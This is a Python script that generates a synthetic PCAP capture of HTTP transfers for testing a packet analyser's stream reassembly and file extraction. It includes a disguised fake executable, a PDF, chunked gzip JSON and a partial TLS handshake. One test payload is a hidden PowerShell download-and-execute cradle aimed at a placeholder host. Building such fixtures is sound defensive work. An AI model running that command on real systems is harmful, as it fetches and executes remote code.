"""Gera uma captura PCAP sintética (só biblioteca padrão) com transferências HTTP em claro,
para testar o fluxo TCP e a extração de ficheiros do PCAP Analyzer.

Os «ficheiros» são inofensivos: só têm os primeiros bytes (a «assinatura») de um executável
Windows ou de um PDF, seguidos de texto. Não executam nada.

Uso: python gerar_captura_ficheiros.py captura-ficheiros.pcap
"""
import gzip, random, struct, sys

random.seed(11)
out = sys.argv[1]
pkts = []


def csum(b):
    if len(b) % 2:
        b += b"\0"
    s = sum(struct.unpack("!%dH" % (len(b) // 2), b))
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return ~s & 0xFFFF


def ip(src, dst, payload):
    h = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(payload), random.randint(0, 65535), 0x4000, 64, 6, 0,
                    bytes(map(int, src.split("."))), bytes(map(int, dst.split("."))))
    h = h[:10] + struct.pack("!H", csum(h)) + h[12:]
    return h + payload


def tcp(sp, dp, flags, seq, ack, data=b""):
    return struct.pack("!HHIIBBHHH", sp, dp, seq, ack, 0x50, flags, 64240, 0, 0) + data


def eth(p):
    return b"\x08\x00\x27\x11\x22\x33" + b"\x08\x00\x27\xaa\xbb\xcc" + b"\x08\x00" + p


def add(t, src, dst, sp, dp, flags, seq, ack, data=b""):
    pkts.append((t, eth(ip(src, dst, tcp(sp, dp, flags, seq, ack, data)))))


CLI, SRV = "10.0.0.20", "203.0.113.45"
MSS = 1000
t = 1_700_100_000.0


def http_get(sport, path, resp_head, body, drop=(), swap=False, dup=False, host="files.example", cseq=1000, sseq=5000):
    """Uma ligação TCP com um GET e a resposta partida em segmentos.
    drop: índices de segmentos que se perdem; swap: troca dois segmentos; dup: retransmite um."""
    global t
    req = ("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n" % (path, host)).encode()
    add(t, CLI, SRV, sport, 80, 0x02, cseq, 0)
    add(t + 0.01, SRV, CLI, 80, sport, 0x12, sseq, cseq + 1)
    add(t + 0.02, CLI, SRV, sport, 80, 0x10, cseq + 1, sseq + 1)
    add(t + 0.03, CLI, SRV, sport, 80, 0x18, cseq + 1, sseq + 1, req)
    resp = resp_head + body
    segs = [(i, resp[i:i + MSS]) for i in range(0, len(resp), MSS)]
    order = list(range(len(segs)))
    if swap and len(order) > 3:
        order[1], order[2] = order[2], order[1]
    ts = t + 0.05
    seq0 = sseq + 1
    for k in order:
        off, data = segs[k]
        if k in drop:
            continue
        add(ts, SRV, CLI, 80, sport, 0x10, seq0 + off, cseq + 1 + len(req), data)
        ts += 0.002
        if dup and k == 1:
            add(ts, SRV, CLI, 80, sport, 0x10, seq0 + off, cseq + 1 + len(req), data)
            ts += 0.002
    add(ts, SRV, CLI, 80, sport, 0x11, seq0 + len(resp), cseq + 1 + len(req))
    add(ts + 0.01, CLI, SRV, sport, 80, 0x11, cseq + 1 + len(req), seq0 + len(resp) + 1)
    t = ts + 1.0


def head(ctype, n, extra=""):
    return ("HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: %s\r\nContent-Length: %d\r\n%s\r\n" % (ctype, n, extra)).encode()


# 1. «Executável» que se faz passar por imagem: assinatura MZ, segmentos fora de ordem e uma retransmissão
pe = b"MZ" + b"\x90" * 62 + b"PE\0\0" + (b"HARMLESS TEST FILE. This is not a real executable. " * 90)
http_get(40001, "/img/logo.png", head("image/png", len(pe)), pe, swap=True, dup=True)

# 2. PDF com nome dado por Content-Disposition
pdf = b"%PDF-1.4\n" + (b"Test report with fictional content.\n" * 120) + b"%%EOF\n"
http_get(40002, "/download?id=42", head("application/pdf", len(pdf), 'Content-Disposition: attachment; filename="quarterly-report.pdf"\r\n'), pdf)

# 3. JSON com gzip e transferência em blocos (chunked)
js = gzip.compress((b'{"data": [' + b",".join(b'{"id": %d, "valor": "x"}' % i for i in range(400)) + b"]}"))
chunks = b""
for i in range(0, len(js), 700):
    c = js[i:i + 700]
    chunks += b"%x\r\n" % len(c) + c + b"\r\n"
chunks += b"0\r\n\r\n"
hd = b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Encoding: gzip\r\nTransfer-Encoding: chunked\r\n\r\n"
http_get(40003, "/api/data.json", hd, chunks)

# 4. Script PowerShell em texto simples, com uma perda de segmento (captura incompleta)
ps = b"powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://files.example/x')\"\n" * 80
http_get(40004, "/s/setup.ps1", head("text/plain", len(ps)), ps, drop=(3,))

# 5. Ligação TLS: só aparece o início do handshake, o resto é cifrado
add(t, CLI, SRV, 40005, 443, 0x02, 7000, 0)
add(t + 0.01, SRV, CLI, 443, 40005, 0x12, 9000, 7001)
add(t + 0.02, CLI, SRV, 40005, 443, 0x10, 7001, 9001)
hello = b"\x16\x03\x01\x00\x30" + bytes(random.randint(0, 255) for _ in range(0x30))
add(t + 0.03, CLI, SRV, 40005, 443, 0x18, 7001, 9001, hello)

with open(out, "wb") as f:
    f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
    for ts, d in sorted(pkts, key=lambda x: x[0]):
        sec = int(ts)
        f.write(struct.pack("<IIII", sec, int((ts - sec) * 1e6), len(d), len(d)) + d)
print("escrito", out, len(pkts), "pacotes")
